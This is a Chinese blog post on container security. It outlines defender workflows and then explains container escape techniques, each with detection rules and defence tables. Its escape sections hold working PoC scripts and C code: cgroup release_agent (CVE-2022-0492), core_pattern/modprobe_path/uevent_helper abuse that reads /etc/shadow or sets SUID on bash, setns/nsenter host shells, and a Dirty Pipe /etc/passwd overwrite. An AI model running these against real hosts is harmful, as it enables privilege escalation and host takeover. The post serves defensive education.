---
layout:     post
title:      Linux 安全对抗收集（容器篇）
subtitle:   容器安全系统梳理及攻防原理（持续更新）
date:       2026-05-06
author:     pandaychen
header-img:
catalog: true
tags:
    - Linux
    - Container
---

##  0x00    前言

####    容器 VS 虚拟机
-   虚拟机（VM）通过 Hypervisor 提供硬件级隔离，每个 VM 拥有独立的内核
-   容器非轻量级虚拟机，它本质上只是宿主机上一个被 namespaces（命名空间）和 cgroups（控制组）包装过的普通进程。所有容器共享同一个宿主机内核。Namespaces 决定了进程能"看到"什么（视图隔离），cgroups 决定了进程能用多少资源（配额隔离）

```text
        ┌─────────────────────────────────────────────────┐
        │              虚拟机架构（每 VM 独立内核）          │
        │  ┌─────────┐ ┌─────────┐ ┌─────────┐            │
        │  │Guest 内核│ │Guest 内核│ │Guest 内核│           │
        │  └────┬────┘ └────┬────┘ └────┬────┘            │
        │       │           │           │                 │
        │  ┌────┴───────────┴───────────┴────┐            │
        │  │          Hypervisor / VMM        │           │
        │  └────────────────┬────────────────┘            │
        │                   │                             │
        └───────────────────┼─────────────────────────────┘
                            │
                         硬件 CPU

        ┌──────────────────────────────────────────────────┐
        │       容器架构（共享宿主内核，仅视图隔离）            │
        │  ┌─────────┐ ┌─────────┐ ┌─────────┐            │
        │  │  容器 A  │ │  容器 B  │ │  容器 C  │  ← 进程   │
        │  │NS+Cgroup│ │NS+Cgroup│ │NS+Cgroup│            │ 
        │  └────┬────┘ └────┬────┘ └────┬────┘            │
        │       └───────────┼───────────┘                 │
        │              ┌────┴────┐                         │
        │              │宿主机内核│  ← 唯一真实世界           │
        │              └────┬────┘                         │
        └───────────────────┼──────────────────────────────┘
                            │
                         硬件 CPU
```


####    容器的攻击链路

1.  第一步：通过容器应用攻击容器，攻击者通过weblogic远程代码执行漏洞（CVE-2021-2382），获取了一个容器的控制权
2.  第二步：通过失陷容器攻击其它容器，获取容器控制权后，可通过nmap等网络探测方式发现可访问的容器端口
3.  第三步：通过容器攻击宿主机，若docker、containered等存在容器逃逸漏洞，可利用此漏洞获取宿主机的控制权
4.  第四步：通过容器攻击集群，若K8S存在8080、6443未授权访问，可通过容器访问K8S master api进行恶意调用（token权限过大）

####    容器安全的核心环节

包括攻击风险评估、风险收敛整改、攻击行为监控、攻击事件响应、溯源分析报告共五个环节，可实现容器全生命周期的主动防御效果

![container-sec-1]()

##  0x01    五个阶段

####    第一阶段：容器攻击风险评估

在攻防演习前期，最重要就是做好攻击风险评估，包括资产梳理、漏洞检查、基线检查、弱口令检查等等。其中最重要就是做好资产梳理。根据过去攻防实战演练的经验，有不少组织机构对于自己的资产情况把控不够，导致部分资产未能纳入有效监测，形成了防护薄弱点。

攻击队在发起进攻前，会先收集这些薄弱点，并以此为跳板攻入企业关键系统。所以，提前对资产进行评估，收敛对外暴露的攻击面变得尤为重要

**工作负载可视化，消除容器资产盲点**

在云原生环境下，防守方在演习前期一定要对容器资产进行清点，尤其是梳理内网集群&非集群管理的系统资产，并且把资产对应到人。最重要的是要对核心业务资产进行深度透视，尤其是靶标系统、集权系统等。基于资产看板，在发生入侵事件时，就可以快速反查容器业务应用，协助定位入侵的入口点以及影响范围。例如，在攻击者利用0day/1day漏洞时，防守方可通过应用级别的资产排查，分析现有业务受漏洞影响范围。

![container-sec-2]()

**梳理不合规资产**

1.  梳理集群与外部系统的边界。首先，梳理集群对外暴露服务，如使用主机网络暴露服务，使用nodeport暴露服务。其次，梳理集群内对外访问情况，发现不合规的对外访问行为
2.  梳理特权容器。主要包括Privileged 特权容器、高Capabilities的容器、挂载敏感目录的容器、Root账号的容器、Host模式运行的容器、共享主机namespace的容器 、共享主机设备的容器 、CPU/内存使用不设限的容器等
3.  发现不合规应用。主要是针对容器中的ssh、sudo、ftp、vsftp等资产

**细粒度梳理供应链软件成分，做好软件治理**

通过资产细粒度清点，还能实现供应链的安全管控。对于企业组织来说，容器制品供应链环节的安全性也非常重要。尤其是随着云原生应用制品越来越多样化，像容器镜像、 helm charts 都是常见的制品格式。一方面，需要在应用构建阶段保证制品的安全性；另一方面需要在制品入库；分发和部署时刻建立对应的合规检查、访问控制，安全扫描、审计和准入、准出的校验机制，保证制品源头的安全性。因此，在攻防演习前，要做好软件供应链的资产台账，包括运行的应用、中间件、数据库、安装包、框架语言包（java、go、ruby、nodejs、python、php）等，发现其安装路径、版本信息和配置情况

![container-sec-3]()

####    第二阶段：容器风险收敛加固

在攻防演练中，前期的准备工作包括脆弱性整改、漏洞缓解、靶机加固整改、集权系统监控等。可以把这些技术性工作概括为风险收敛与安全加固两个方向

对防守方来说，针对云原生风险收敛加固，可以从梳理系统脆弱性&整改、微隔离加固等方面实现风险收敛与安全加固

**容器脆弱性评估与整改**

攻防演习前，需要全面排查内网安全隐患，发现并协助整改容器环境的脆弱性存留。通过各种不同的方法修复可能被攻击者利用的漏洞，加强系统安全配置，增加攻击者入侵的难度，提升安全防范水平。它与攻击面收敛、漏洞修复、安全策略优化等工作形成了完整的风险管理闭环

![container-sec-4]()

此外，应急响应工作也非常重要，企业组织需要那些具备专业的漏洞研究人员和漏洞应急响应流程的安全厂商，能够在24小时内，提供应急响应方案。一旦演习期间发现有高危漏洞的情报，需要第一时间跟进

![container-sec-5]()

**重点系统微隔离控制**

在实战化对抗中，可以预见的是攻击者一定会对演习目标系统展开高强度的远程攻击。在不限制攻击路径的前提下，以控制业务系统、获取重要数据为最终目的，全面展开攻击。为此防守方需要在演习前期对重要系统进行微隔离控制，主要包括两个方面工作：

-   对外，需要梳理容器集群与外部系统的边界，梳理集群对外暴露的服务及集群内对外访问情况，进行合规控制
-   对内，需要梳理容器内的重要系统（集群系统、靶标系统）在内网的访问模型，形成访问控制基线

![container-sec-6]()

####    第三阶段：容器攻击行为监控

攻防演练开始之后，红队完全按照攻击者的思维，发起高强度、高水平的网络攻击。因此，对蓝队来说，监控是能够及时发现攻击至关重要的一步。需要提供多锚点的检测能力，能够实时、准确地感知入侵事件，发现失陷容器（覆盖所有的攻击链路）

![container-sec-7]()


**容器攻击事件监测**

虽然预防性安全技术能够应对已知的基于签名的威胁，但蓝队仍需要网络安全监控来识别更复杂的威胁。因此，防守方需要利用前期部署的主机、容器攻击监控体系，实时发现攻击行为，并按照攻击告警监控流程进行上报。除了能够对已知特征威胁进行检测，也能对恶意行为进行检测，还能进行异常检测

![container-sec-8]()

1、基于已知特征的威胁检测：可对容器内的文件、代码、脚本等进行已知特征的检测，可实时发现容器中的病毒、挖矿、webshell等已知威胁

![container-sec-9]()

2、基于恶意行为的检测。基于对恶意行为模式的定义，可对容器及编排工具的黑客攻击行为进行实时检测

-   首先，可检测容器内无文件攻击，支持发现内存webshell、shellcode和加载动态链接库等多种内存木马
-   其次，可检测容器逃逸行为，支持发现K8S组件漏洞逃逸、内核漏洞逃逸、容器漏洞逃逸、敏感挂载逃逸等行为
-   最后，可检测K8S API恶意行为，支持包括匿名用户登陆、secrets获取、API server可疑操作等

3、基于异常行为的检测。可对容器内进程、网络等行为进行学习建立模型，从而发现异常入侵。针对重要的容器靶机、集群系统进行提前学习，形成稳定的模型，一旦发现异常进程启动、异常端口监听、异常网络连接和异常文件操作就立即报警

![container-sec-10]()

**处理容器攻击事件**

在检测到⼊侵事件之后，对于失陷容器需要进⾏快速的安全响应，把损失降到最低。能够实施不同细粒度的管控措施，在容器层面可以直接隔离、暂停、查杀容器，在容器行为层面可以阻断进程、隔离文件、封禁IP，不允许有问题的工作负载进行访问或被访问。

**入侵规则持续运营**

在收集到攻防过程中新型的入侵姿势等信息之后，会快速响应生成系统规则，通过规则更新的方式增强产品入侵检测能力

####    第四阶段：容器攻击事件响应

一旦确定了告警的真实性，安全专家要通过主机、容器上的日志以及系统告警等信息，对攻击事件进行调查，并生成入侵事件调查报告。最重要是做失陷范围排查、攻击过程还原

**容器攻击过程还原**

通过对被攻击资产的分析与溯源，还原攻击路径与攻击手法，用户不仅能够有效提升攻防演练效果，还可增强常态化安全防御能力，将攻击事件转换为防御势能，避免二次攻击事件的发生

![container-sec-11]()

**容器失陷范围排查**

根据现有信息找出一台确认失陷的主机/容器信息，然后以这台失陷主机的数据以及它的互联关系为线索，在用户系统中展开内网溯源，确认是否存在被横向渗透的主机/容器，并循环此过程，逐步找出所有失陷主机/容器，确认攻击影响面及具体的失陷范围，将攻击队彻底清除出内网

![container-sec-12]()

####    第五阶段：容器溯源分析报告

可通过收集容器相关行为数据，包括API调用行为日志、容器进程事件、容器网络事件、容器文件事件、k8s审计日志事件等等，结合ATT&CK框架模型，通过大数据工具来进行安全威胁分析，确定攻击的影响范围和入侵路径，通过威胁狩猎主动发现内部潜在的其它威胁

防守方在完成攻击确认到调查、还原的整个流程之后，需要整理出一份防守报告，阐述攻击的真实性、攻击的覆盖范围、攻击者的攻击路径及行为，并将报告提交给组织方

![container-sec-13]()

##  0x0    容器逃逸技术介绍

####   案例一：privileged 特权模式直接挂载目录

在Docker容器启动时如果添加了 `--privileged`参数，就会以特权模式启动docker，即具备所有的**Capabilities**，在容器中可以通过`cat /proc/self/status | grep CapEff` 来判断容器是否以特权模式启动

```bash
docker run -it --rm --privileged ubuntu /bin/bash

root@6e27250bc3f8:/# cat /proc/self/status | grep CapEff
CapEff: 000001ffffffffff

#通过capsh可以看到其所具有的capability权限
[root@VM-0-8-rockylinux ~]# capsh --decode=000001ffffffffff
0x000001ffffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read,cap_perfmon,cap_bpf,cap_checkpoint_restore
```

以特权模式运行的docker容器具有所有的capability权限，即可以访问所有device以及具有挂载的操作权限。此时可以先将其挂载到容器中，然后使用chroot获取一个以宿主机根目录为根目录的shell来拿到宿主机的权限。

```bash
root@6e27250bc3f8:/# mkdir /pwn
root@6e27250bc3f8:/# ^C
root@6e27250bc3f8:/# ^C
root@6e27250bc3f8:/# mount /dev/vda1 /pwn
root@6e27250bc3f8:/# chroot /pwn
sh-5.1# 
sh-5.1# ls  #宿主机 / 目录视图
1  afs  bin  boot  data  dev  etc  home  lib  lib64  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var
sh-5.1# 
```

此时即可访问宿主机下的所有文件，也可以挂载到`/etc`写计划任务进行反弹shell拿宿主机权限

####    案例二：notify_on_release机制逃逸

notify\_on\_release机制逃逸


####    案例三：docker.sock挂载逃逸
Docker中client和server的通信默认使用`docker.sock`，当容器中进程需要与Docker daemon进行通信时，容器需要挂载`/var/run/docker.sock`文件。当容器访问docker socket时，可通过与docker daemon的通信对其进行恶意操纵完成逃逸。若容器A可以访问docker socket，便可在其内部安装client（docker），通过`docker.sock`与宿主机的server（docker daemon）进行交互，创建运行并切换至不安全的容器B，最终在容器B中控制宿主机




####    案例四：devices.allow逃逸


####    案例四：内核漏洞相关
列举几个典型的case：

**1、runC容器逃逸漏洞 CVE-2019-5736**

Docker 18.09.2之前的版本中使用了的runc版本小于1.0-rc6，因此允许攻击者重写宿主机上的runc 二进制文件，攻击者可以在宿主机上以root身份执行命令。利用条件：Docker版本 < 18.09.2，runc版本< 1.0-rc6

**2、Docker cp 命令容器逃逸攻击漏洞 CVE-2019-14271**

当Docker宿主机使用`cp`命令时，会调用辅助进程`docker-tar`，该进程没有被容器化，且会在运行时动态加载一些`libnss.so`库。黑客可以通过在容器中替换`libnss.so`等库，将代码注入到`docker-tar`中。当Docker用户尝试从容器中拷贝文件时将会执行恶意代码，成功实现Docker逃逸，获得宿主机root权限

**3、DirtyCow CVE-2016-5195**

Dirty Cow（CVE-2016-5195）是Linux内核中的权限提升漏洞，通过它可实现Docker容器逃逸，获得root权限的shell。Docker 与 宿主机共享内核，因此容器需要在存在dirtyCow漏洞的宿主机里

**4、DirtyPipe CVE-2022-0847 脏管道**

Dirtypipe漏洞允许向任意可读文件中写数据，可造成非特权进程向root进程注入代码

##  0x  seccomp-BPF AND capabilities
容器安全的两道防线
土法炼钢

##  0x0 

####    逃逸分类

| 层次              | 描述                               | 比例 | 典型代表                                       |
| --------------- | -------------------------------- | -------- | ------------------------------------------ |
| 第一层：配置不当        | 特权容器、危险挂载、过度 capabilities        | 90%+     | \--privileged、hostPID、挂载 `/`                 |
| 第二层：隔离机制设计假设被打破 | 内核 helper、页缓存、copy-up 等未考虑 NS 隔离 | \~8%     | cgroup release\_agent、Dirty Pipe、OverlayFS |
| 第三层：内核漏洞       | 内核内存破坏类 0day                     | \~2%     | 各类 UAF/堆溢出                                 |

如上表，第一层是"运维失误"，第二层是"内核设计缺陷"，第三层是内核漏洞

本章节聚焦第二层与第一层的交界地带：直接与宿主内核对话的逃逸技术。它们之所以危险，是因为攻击者并不需要打内核内存破坏漏洞，而是利用内核自身提供的、本应"只给宿主 root 用"的合法机制，而这些机制压根不感知容器的命名空间边界

####    技术一：Cgroup release_agent 利用（CVE-2022-0492）

1、原理

Cgroup v1 提供了一个 release_agent 机制：当某个 cgroup 中最后一个进程退出时，内核会调用该 cgroup 配置的 release_agent 脚本。**关键问题在于该脚本是以 root 身份、在宿主机初始命名空间（initial namespace）中执行的，相当于直接以宿主机 root 身份运行任意命令**。release_agent 的初衷是做资源清理（比如回收 cgroup 目录），但它本质上是宿主机的一个"以 root 主动执行任意路径脚本"的钩子，与容器隔离毫无关系

```text
   容器内进程退出 cgroup
            │
            ▼
   内核检测 cgroup 为空（notify_on_release=1）
            │
            ▼
   内核以 init_ns root 身份调用 release_agent 路径
            │
            ▼
   ★ 在宿主机初始命名空间执行 ★（不受容器 NS 约束）
```

2、漏洞根因

正常情况下，设置 release_agent 需要 `CAP_SYS_ADMIN` 权限。但 CVE-2022-0492 的根因在于内核 `cgroup_release_agent_write()` 函数在检查权限时，使用的是 `ns_capable()` 而非 `ns_capable(..., &init_user_ns)`，`ns_capable()` 默认针对当前进程所在的 user namespace 进行检查。这意味着，一个普通容器进程只要能通过 `unshare -Ur` 创建一个新的 user namespace，就能在该新 userns 内获得 `CAP_SYS_ADMIN`（user namespace 的特性：在新 userns 内自动拥有全部 capabilities），从而满足检查，进而设置 release_agent

3、修复
补丁（内核 5.17 合入）将检查改为 `ns_capable(..., &init_user_ns)`，强制要求权限来自初始用户命名空间

4、PoC 代码

```bash
#!/bin/bash
# CVE-2022-0492 cgroup v1 release_agent 逃逸 PoC
# 前提：容器允许 user namespace（未禁用 unshare -Ur）

# 1. 创建新的 user + mount + cgroup namespace，在其中获得 CAP_SYS_ADMIN
unshare -urmc bash -c '
  # 2. 挂载一个 cgroup v1 子系统
  mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
  mkdir /tmp/cgrp/x

  # 3. 开启 notify_on_release
  echo 1 > /tmp/cgrp/x/notify_on_release

  # 4. 获取容器在宿主机上的真实路径（overlay upperdir）
  host_path=$(sed -n "s/.*\perdir=\([^,]*\).*/\1/p" /etc/mtab)

  # 5. 将 release_agent 指向宿主机路径下的 payload
  echo "$host_path/cmd" > /tmp/cgrp/x/release_agent
'

# 6. 在容器内写入 payload（对应宿主机 upperdir 路径）
cat > /cmd <<EOF
#!/bin/sh
cat /root/flag.txt > /output 2>&1
EOF
chmod +x /cmd

# 7. 触发：让一个进程进入该 cgroup 然后退出
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs && sleep 1"
```


5、检测规则（参考）

```yaml
- rule: Cgroup release_agent Modified in Container
  desc: 检测容器内修改 cgroup release_agent，疑似 CVE-2022-0492 逃逸
  condition: >
    container.id != host and
    (open_write and fd.name contains "release_agent")
  output: >
    Suspicious release_agent write (user=%user.name
    container=%container.id image=%container.image.repository
    file=%fd.name command=%proc.cmdline)
  priority: WARNING
  tags: [container, escape, mitre_privilege_escalation]
```

6、防御指引

| 防御措施| 	说明| 
| :-----| :---- |
| 升级内核至 5.17+| 	修复权限检查，强制要求 init_user_ns 的 CAP_SYS_ADMIN| 
| 迁移至 cgroup v2| 	v2 的 release_agent 机制被移除/收紧| 
| seccomp 阻止 mount| 	在 seccomp profile 中禁止 mount 系统调用| 
| 禁用 user namespace| 	设置 user.max_user_namespaces=0，阻断 unshare -Ur| 


####    技术二：Namespace 切换 / Unshare 逃逸

1、原理

进程可以主动通过系统调用加入其他 namespace。`setns()` 系统调用允许一个进程通过一个指向 `/proc/<pid>/ns/<type>` 的文件描述符，把自己"切换"到目标进程所在的命名空间。这正是 nsenter 工具的底层实现机制。设想一下，如果容器能访问到宿主机进程的 namespace fd（例如特权容器 + hostPID），那么容器进程可以直接 `setns` 进入宿主机 PID/mount/net 等命名空间，从而"逃出"容器


| 系统调用	| 作用	| 是否创建新进程	| 典型场景| 
| :-----| :---- | :-----| :---- |
| clone()	| 创建新进程并可同时进入新的命名空间	| 是（新进程）	| fork 出隔离子进程| 
| unshare()	| 将当前进程移入新创建的命名空间	| 否（修改自身）	| 容器 runtime 自隔离| 
| setns()	| 将当前进程加入一个已存在的命名空间（通过 fd）	| 否（修改自身）| 	nsenter、调试、逃逸| 

```
   setns() 工作流：
   ┌──────────────┐         fd = open("/proc/1/ns/mnt")
   │  容器进程     │ ────────────────────────────────────┐
   │  (在容器NS)   │                                       │
   └──────┬───────┘                                       ▼
          │ setns(fd, CLONE_NEWNS)            ┌─────────────────┐
          │ ─────────────────────────────────►│ 宿主机 PID 1 的  │
          │                                    │ mount namespace │
          ▼                                    └─────────────────┘
   ┌──────────────┐
   │  容器进程     │  ← 现在视图切换到宿主机 mount NS
   │ (在宿主NS)   │     可访问宿主机文件系统
   └──────────────┘
```


2、PoC利用：三种场景

**场景 A：特权容器 + hostPID**

最简单。容器拥有宿主机 PID 命名空间，可直接看到并操作 PID 1：

```bash
# 容器以 --privileged --pid=host 启动
nsenter -t 1 -m -u -i -n -- /bin/sh
# 直接获得宿主机 shell
```

**场景 B：CAP_SYS_ADMIN + unshare**

容器拥有 `CAP_SYS_ADMIN`权限，可 `unshare` 新命名空间后挂载宿主机文件系统：

```
unshare -m bash -c '
  mkdir /tmp/host
  mount /dev/sda1 /tmp/host     # 挂载宿主根分区
  chroot /tmp/host /bin/sh
'
```

**场景 C：通过 /proc/pid/root 符号链接**

即使没有 hostPID，若挂载了宿主机 `/proc` 或可访问某宿主进程的 `/proc/<pid>/root`：

```bash
ls -la /proc/1/root        # -> 指向宿主机根目录
chroot /proc/1/root /bin/sh
```

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <sched.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char *argv[]) {
    int target_pid = 1;  // 宿主机 init 进程

    // 1. 打开目标进程各命名空间的 fd
    char ns_path[64];
    snprintf(ns_path, sizeof(ns_path), "/proc/%d/ns/mnt", target_pid);
    int mnt_fd = open(ns_path, O_RDONLY);

    snprintf(ns_path, sizeof(ns_path), "/proc/%d/ns/pid", target_pid);
    int pid_fd = open(ns_path, O_RDONLY);

    snprintf(ns_path, sizeof(ns_path), "/proc/%d/ns/net", target_pid);
    int net_fd = open(ns_path, O_RDONLY);

    // 2. 依次 setns 加入宿主机命名空间
    setns(mnt_fd, CLONE_NEWNS);
    setns(pid_fd,  CLONE_NEWPID);
    setns(net_fd,  CLONE_NEWNET);

    // 3. 切换根目录并执行宿主机 shell
    chdir("/proc/1/root");
    chroot("/proc/1/root");
    execl("/bin/sh", "sh", NULL);

    return 0;
}
```


3、检测规则

```yaml
- rule: Namespace Enter From Container
  desc: 检测容器内执行 nsenter/unshare，疑似命名空间逃逸
  condition: >
    container.id != host and
    (proc.name in (nsenter, unshare) or
     spawned_process and proc.args contains "/proc/")
  output: >
    Namespace manipulation in container
    (user=%user.name container=%container.id
    proc=%proc.name args=%proc.cmdline)
  priority: CRITICAL
  tags: [container, escape]
```

4、防御指引

| 防御措施| 	说明| 
| :-----| :---- | 
| 禁止 hostPID / hostIPC / hostNetwork	| 切断容器访问宿主进程的 namespace fd| 
| 限制 user namespace	| user.max_user_namespaces=0| 
| seccomp 阻止 setns/unshare	| 在 seccomp profile 中 deny 这两个系统调用| 
| 避免特权容器| 	杜绝 --privileged，按需授予单个 capability| 


####    技术三：procfs/sysfs 滥用
1、原理

Linux 内核提供了一系列 "helper" 机制：当某些内核事件发生时，内核会主动调用用户空间配置的某个程序路径。这些 helper 的设计早于容器化时代，它们完全不受命名空间隔离约束，且执行身份为宿主机 root（pid 1 上下文）。这意味着只要容器能写这些 `/proc/sys/...` 或 `/sys/...` 等路径，就等于获得了一个宿主机 root 命令执行钩子

2、三个高危路径

|路径| 	触发时机| 	执行身份| 	危险性| 
| :-----| :---- | :-----| :---- | 
| /proc/sys/kernel/core_pattern| 	进程崩溃产生 core dump| 	宿主 root，在崩溃进程的 cwd	| 极高| 
| /proc/sys/kernel/modprobe_path| 	内核请求加载模块| 	宿主 root| 	极高| 
| /sys/kernel/uevent_helper| 	设备热插拔事件| 	宿主 root| 	高| 

todo

3、PoC：core_pattern 逃逸

`core_pattern` 以 `|` 开头时，内核会将崩溃进程的 core dump 通过管道传给指定程序，该程序以宿主机 root 身份执行

```bash
#!/bin/bash
# core_pattern 逃逸 PoC（需要容器能写 /proc/sys/kernel/core_pattern）

# 1. 获取容器在宿主机的真实路径
host_path=$(sed -n "s/.*\perdir=\([^,]*\).*/\1/p" /etc/mtab)

# 2. 准备 payload，输出到容器内可见路径
cat > /cmd <<EOF
#!/bin/sh
id > $host_path/output
cat /etc/shadow >> $host_path/output
EOF
chmod +x /cmd

# 3. 将 core_pattern 指向 payload（| 表示管道执行）
echo "|$host_path/cmd" > /proc/sys/kernel/core_pattern

# 4. 触发一个进程崩溃，内核将以 root 调用 /cmd
sleep 1000 &
kill -SIGSEGV %1
wait

# 5. 读取结果
cat /output
```

```text
   触发流程：
   ┌─────────────┐    SIGSEGV     ┌──────────────┐
   │ sleep 1000  │ ─────────────► │  内核收到崩溃  │
   └─────────────┘                └──────┬───────┘
                                         │ 查 core_pattern
                                         ▼
                              ┌────────────────────┐
                              │ |<host_path>/cmd    │
                              └─────────┬──────────┘
                                         │ 以宿主 root 执行
                                         ▼
                              ┌────────────────────┐
                              │ /cmd 在宿主 NS 运行 │
                              │ → 写出 shadow       │
                              └────────────────────┘
```


4、PoC：modprobe_path 滥用

`modprobe_path` 在内核需要加载未知模块时被调用，例如执行一个未知二进制格式：

```bash
# 1. 获取宿主路径并准备 payload
host_path=$(sed -n "s/.*\perdir=\([^,]*\).*/\1/p" /etc/mtab)
echo -e "#!/bin/sh\nchmod 4777 /bin/bash" > /cmd
chmod +x /cmd

# 2. 覆盖 modprobe_path
echo "$host_path/cmd" > /proc/sys/kernel/modprobe_path

# 3. 触发：执行一个未知 magic 的二进制
#   内核会调用 modprobe_path 指向的程序
echo -ne '\xff\xff\xff\xff' > /tmp/unknown
chmod +x /tmp/unknown
/tmp/unknown 2>/dev/null

# 4. 现在 /bin/bash 是 SUID root
/bin/bash -p
```

5、PoC：uevent_helper 滥用

```bash
host_path=$(sed -n "s/.*\perdir=\([^,]*\).*/\1/p" /etc/mtab)
echo -e "#!/bin/sh\n$host_path/cmd_payload" > /cmd
chmod +x /cmd
echo "$host_path/cmd" > /sys/kernel/uevent_helper
# 触发一个 uevent（如操作 /sys/class/net 设备）
echo "change" > /sys/class/net/eth0/uevent
```

6、检测规则

```yaml
- rule: Kernel Helper Path Modified in Container
  desc: 检测容器内修改 core_pattern/modprobe_path/uevent_helper
  condition: >
    container.id != host and
    open_write and
    (fd.name=/proc/sys/kernel/core_pattern or
     fd.name=/proc/sys/kernel/modprobe_path or
     fd.name=/sys/kernel/uevent_helper)
  output: >
    Kernel helper path tampering
    (file=%fd.name container=%container.id
    proc=%proc.cmdline user=%user.name)
  priority: CRITICAL
  tags: [container, escape, kernel]
```

todo


7、防御

| 防御措施| 	说明| 
| :-----| :---- |
| /proc 和 /sys 只读挂载| 	容器 runtime 默认应只读挂载 procfs/sysfs| 
| AppArmor/SELinux 屏蔽	profile 中 deny 写这些危险路径| 
| 禁止特权容器	写 /proc/sys 需要 CAP_SYS_ADMIN| 
| 内核 hardening	部分发行版可配置 kernel.modules_disabled=1| 

####    技术四：页缓存共享攻击（Dirty Pipe, CVE-2022-0847）
1、原理

利用的原理是 Linux 页缓存（page cache）的全局共享特性，配合一个内核 bug，实现"以普通权限覆盖只读文件内容"，具体原理分析可以参考[Linux 内核CVE：CVE-2022-0847](https://pandaychen.github.io/2025/08/03/A-LINUX-KERNEL-CVE-2022-0847/)

Linux 通过页缓存加速文件 I/O。同一个文件的所有进程共享同一份页缓存副本，与命名空间无关。这意味着容器内进程修改页缓存，等于修改了宿主机上所有进程看到的文件内容。漏洞根因是在 `splice()` 系统调用向 pipe 写入数据的路径中，内核未正确清除 `pipe_buffer` 结构体中的 `PIPE_BUF_FLAG_CAN_MERGE` 标志位。正常情况下 pipe 写入应该追加在末尾，但由于该标志位残留，写入会"合并"到 `splice` 进来的那个页——而这个页正是目标文件在页缓存中的页。这个攻击的效果是攻击者可以对任意有读权限的文件（包括只读挂载的文件）进行任意写入，覆盖其页缓存内容

```text
   正常 pipe 写入：追加到 pipe 末尾新页
   ┌────┬────┬────┬────┐
   │ p0 │ p1 │ p2 │ p3 │  ← write 在末尾追加
   └────┴────┴────┴────┘

   Dirty Pipe：splice 注入目标文件页，CAN_MERGE 残留
   ┌────┬────┬────┬──────────────┐
   │ p0 │ p1 │ p2 │ 目标文件页!!  │  ← write 覆盖了目标文件页缓存
   └────┴────┴────┴──────┬───────┘
                         │ 该页同时映射到目标文件
                         ▼
                  文件内容被篡改（绕过 VFS 权限）
```

利用代码如下：

```c
#define _GNU_SOURCE
#include <unistd.h>
#include <fcntl.h>
#include <stdio.h>
#include <sys/stat.h>

int main() {
    const char *target = "/etc/passwd";
    // 要写入的内容：在偏移 1 处覆盖，使 root 行密码置空
    const char *data = "toor::0:0:root:/root:/bin/sh\n";

    // 步骤 1：以只读方式打开目标文件（只需读权限即可！）
    int fd = open(target, O_RDONLY);
    if (fd < 0) { perror("open"); return 1; }

    // 步骤 2：创建一个 pipe
    int p[2];
    pipe(p);

    // 步骤 3：填满 pipe（16 个页，让所有 pipe_buffer 的 CAN_MERGE 置位）
    char buf[4096];
    for (int i = 0; i < 16; i++) {
        write(p[1], buf, sizeof(buf));
    }

    // 步骤 4：排出 1 个字节（让 pipe 头部空出一个页，offset=1）
    read(p[0], buf, 1);

    // 步骤 5：用 splice 把目标文件偏移 1 处的 1 字节"注入"pipe
    //   关键：这一步让目标文件的页进入 pipe_buffer，
    //        但 CAN_MERGE 标志位未被清除
    loff_t offset = 1;
    ssize_t nbytes = splice(fd, &offset, p[1], NULL, 1, 0);
    if (nbytes < 0) { perror("splice"); return 1; }

    // 步骤 6：向 pipe 写入数据 —— 由于 CAN_MERGE 残留，
    //   数据被合并到目标文件页缓存，等于覆盖文件偏移 1 处内容
    write(p[1], data, strlen(data));

    printf("[+] 文件页缓存已被覆盖\n");
    close(fd);
    return 0;
}
```

2、容器逃逸路径

容器内的攻击目标通常是宿主机文件系统中存在的 SUID 二进制（如 `/bin/su`、`/usr/bin/passwd`），它们通过容器 overlay 挂载仍然映射到同一份页缓存。攻击者覆盖 SUID 二进制的内容为恶意 shellcode，随后宿主机或高权限进程执行它即可获得 root

todo

```text
   容器内                          宿主机
   ┌──────────────────┐           ┌──────────────────────┐
   │ 覆盖 /bin/passwd │            │                      │
   │ 页缓存为 shellcode│ ──同一页缓存─►│ /bin/passwd 内容被改 │
   └──────────────────┘           │                      │
                                  │ 任意用户执行 su       │
                                  │ → 运行 shellcode     │
                                  │ → 宿主 root shell    │
                                  └──────────────────────┘
```

3、关键特性

| 特性| 	说明| 
| :-----| :---- |
| 无需 capabilities	| 只要能读目标文件即可，普通用户权限足矣| 
| 无竞态条件| 	同步操作，100% 可靠，非 TOCTOU| 
| readOnly 挂载无效| 	只读挂载只影响 VFS 写路径，页缓存绕过 VFS| 
| 重启失效| 	页缓存是内存态，重启后恢复磁盘原始内容| 
| 影响内核范围| 	5.8 ≤ 内核 < 5.16.11 / 5.15.25 / 5.10.102| 

4、检测规则

```yaml
- rule: Dirty Pipe File Overwrite Attempt
  desc: 检测 splice 后立即 write 的模式，疑似 CVE-2022-0847
  condition: >
    syscall.splice and
    (syscall.write within 1s) and
    proc.container.id != ""
  output: >
    Possible Dirty Pipe exploitation
    (container=%container.id proc=%proc.cmdline
    file=%syscall.splice.args.fd_out)
  priority: CRITICAL
  tags: [cve-2022-0847, container_escape]
```

todo

5、防御

| 防御措施	| 说明| 
| :-----| :---- |
| 升级内核| 	升级到 ≥5.16.11 / ≥5.15.25 / ≥5.10.102| 
| seccomp 阻止 splice/tee/vmsplice| 	deny 这些系统调用可阻断利用路径| 
| Rootless 容器| 	rootless 模式下容器进程映射到非 root uid，限制可写目标| 
| 最小文件权限| 	减少容器可读的 SUID 二进制| 

####    技术五：OverlayFS 漏洞利用（CVE-2023-0386）
1、利用原理

